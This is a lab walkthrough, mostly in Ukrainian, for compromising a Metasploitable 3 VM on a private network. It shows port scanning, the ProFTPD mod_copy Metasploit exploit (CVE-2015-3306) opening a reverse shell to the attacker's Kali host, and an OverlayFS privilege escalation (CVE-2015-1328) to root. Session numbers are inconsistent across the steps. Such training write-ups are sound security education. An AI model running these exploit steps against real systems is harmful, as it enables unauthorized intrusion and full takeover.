# Metasploitable 3 — Walkthrough

## 1. Lab Environment

**Host machine:**
- Kali Linux
- IP address: `192.168.56.108`

**Victim machine:**
- Metasploitable 3 (Ubuntu 14.04)
- IP address: `192.168.56.121`

## 2. Target Discovery

![netdiscover](./src/netdiscover.png)

![ping victim](./src/ping_linux.png)

## 3. Network Scanning and Enumeration

Виконаємо повне сканування портів цільової машини за допомогою Nmap, визначимо запущені служби та їхні версії:

```sh
nmap -sV -sC -p- -oN linux_scan.txt 192.168.56.121
```

![nmap](./src/linux_scan.png)

Переконаємось, що база даних PostgreSQL запущена, статус — `Active`:

```sh
sudo systemctl status postgresql
```

Запустимо Metasploit командою:

```sh
msfconsole
```

Metasploit підтримує інтеграцію з базою даних PostgreSQL, що дозволяє зберігати результати сканування, інформацію про хости, служби та інші результати роботи.

Виконаємо інтегровану команду сканування `db_nmap`, використавши відкриті порти з попереднього сканування Nmap:

```sh
db_nmap -sV -p 21,22,80,445,631,3306,3500,6697,8080 192.168.56.121
```

![db_nmap](./src/db_nmap.png)

Виведемо результати сканування командою `services`:

```sh
services
```

![services](./src/nmap_services.png)

Під час аналізу результатів сканування звернемо увагу на FTP-службу, яка працює на порту `21`.

Для пошуку відомих вразливостей ProFTPD 1.3.5 використаємо SearchSploit у Kali Linux:

```sh
searchsploit proftpd 1.3.5
```

![searchsploit](./src/searchsploitProFTPd1.3.5.png)

Результати пошуку містять експлойти, пов'язані з модулем `mod_copy`, зокрема Exploit-DB 37262.

Вразливість CVE-2015-3306 дозволяє зловмиснику використовувати функціональність копіювання файлів `mod_copy` для несанкціонованих операцій із файловою системою. За певних умов це може призвести до виконання команд на сервері.

Перейдемо в Metasploit та знайдемо відповідний модуль:

```sh
search proftpd
```

![search proftpd](./src/proftpd.png)

Виберемо необхідний модуль:

```sh
use exploit/unix/ftp/proftpd_modcopy_exec
```

Переглянемо доступні параметри:

```sh
show options
```

Змінимо обов'язкові змінні відповідно до лабораторного середовища:

```sh
set RHOSTS 192.168.56.121
set RPORT 80
set RPORT_FTP 21
set SITEPATH /var/www/html
set TARGETURI /
set LHOST 192.168.56.108
set LPORT 4444
```

![use and set VARS](./src/setVARs.png)

Параметри модуля:
- `RHOSTS` — IP-адреса цільової машини.
- `RPORT` — HTTP-порт вебсервера.
- `RPORT_FTP` — порт FTP-служби.
- `SITEPATH` — абсолютний шлях до вебдиректорії, куди модуль копіює PHP payload.
- `TARGETURI` — базовий шлях вебсайту.
- `LHOST` — IP-адреса Kali Linux, на яку повертатиметься зворотне з'єднання.
- `LPORT` — порт для reverse connection.

Запустимо експлойт командою `run`:

```sh
run
```

![run](./src/sessionNotcreated.png)

Після виконання бачимо повідомлення про відкриття command shell session:

```text
Command shell session 2 opened
```

Також у виводі присутнє повідомлення про помилку виконання payload. Однак це не означає, що сесія обов'язково відсутня: перевіримо фактичний стан активних сесій.

Виконаємо команду `sessions`, щоб побачити створені сесії:

```sh
sessions
```

![sessions](./src/sessions.png)

Бачимо, що сесія з ID `1` існує, тому спробуємо підключитися до неї:

```sh
sessions -i 1
```

> ID сесії залежить від поточного запуску Metasploit. У попередніх запусках він може відрізнятися.

![sessions](./src/sessions-i1.png)

Після підключення отримуємо командну оболонку цільової машини.

Перевіримо поточного користувача та його привілеї:

```sh
id
whoami
```

Результат:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Отже, початковий доступ отримано від імені користувача `www-data`.

Спробуємо отримати інтерактивну оболонку:

```sh
python -c 'import pty; pty.spawn("/bin/bash")'
```

[interactive shell obtained](./src/intshell.png)

Перевіримо версію ядра командою `uname -a`, отримуємо:

[uname -a](./src/uname-aPE.png)

```text
Linux metasploitable3-ub1404 3.13.0-24-generic #46-Ubuntu SMP Thu Apr 10 19:11:08 UTC 2014 x86_64 x86_64 x86_64 GNU/Linux
```

Додатково перевіримо версію операційної системи:

```sh
cat /etc/os-release
```
![cat /etc/os-release](./src/catos1.png)

Результат:

```text
PRETTY_NAME="Ubuntu 14.04 LTS"
VERSION_ID="14.04"
```

Під час дослідження відомих вразливостей Linux Kernel знаходимо **CVE-2015-1328 — OverlayFS Local Privilege Escalation**.

Відповідний експлойт опублікований у Exploit-DB під номером `37292`:

[CVE-2015-1328 ExploitDB](./src/ExploitDB_LPE.png)

Вразливість пов'язана з некоректною обробкою OverlayFS у Linux Kernel та за відповідних умов дозволяє локальному користувачу підвищити свої привілеї до root.

> Перед переходом до фонового режиму необхідно вийти з інтерактивної оболонки для сумісності виконання наступного модуля. Інакше виникне помилка виконання.

Для подальшої роботи повернемося до Metasploit, перевівши поточну сесію у фоновий режим, не закриваючи її:

```text
Ctrl + Z
```

Підтвердимо перехід у фоновий режим:

```text
y
```

Знайдемо відповідний модуль для CVE-2015-1328:

```sh
search CVE-2015-1328
```

[search CVE-2015-1328](./src/1328.png)

Бачимо результати пошуку. Виберемо відповідний модуль зі списку:

```sh
use 1
```

Перевіримо, який саме модуль завантажено:

```sh
info
```

Командою `show options` подивимось доступні опції та змінимо необхідні змінні `LPORT`, `LHOST`, `SESSION` командою `set`.

`SESSION` — ID нашої активної фонової сесії. У цьому випадку використовується сесія `9`:

```sh
show options
set SESSION 9
set LHOST 192.168.56.108
set LPORT 4444
```

[show options](./src/showOpt_LPE_MSF.png)

Запустимо команду `run` для виконання локального експлойта:

```sh
run
```

[run id && whoami](./src/rootMSF_LPE.png)

Після успішного виконання перевіримо отримані привілеї:

```sh
id
whoami
```

Очікуваний результат для root:

```text
uid=0(root) gid=0(root) groups=0(root)
root
```

Таким чином, після отримання початкового доступу до системи від імені `www-data` було виконано локальне підвищення привілеїв через Metasploit.


- [Exploit-DB 37262 — ProFTPD 1.3.5 mod_copy](https://www.exploit-db.com/exploits/37262)
- [Exploit-DB 37292 — Linux Kernel OverlayFS LPE](https://www.exploit-db.com/exploits/37292)
- [CVE-2015-3306](https://nvd.nist.gov/vuln/detail/CVE-2015-3306)
- [CVE-2015-1328](https://nvd.nist.gov/vuln/detail/CVE-2015-1328)
- [Metasploit Framework](https://github.com/rapid7/metasploit-framework)
- [SearchSploit / Exploit-DB](https://www.exploit-db.com/)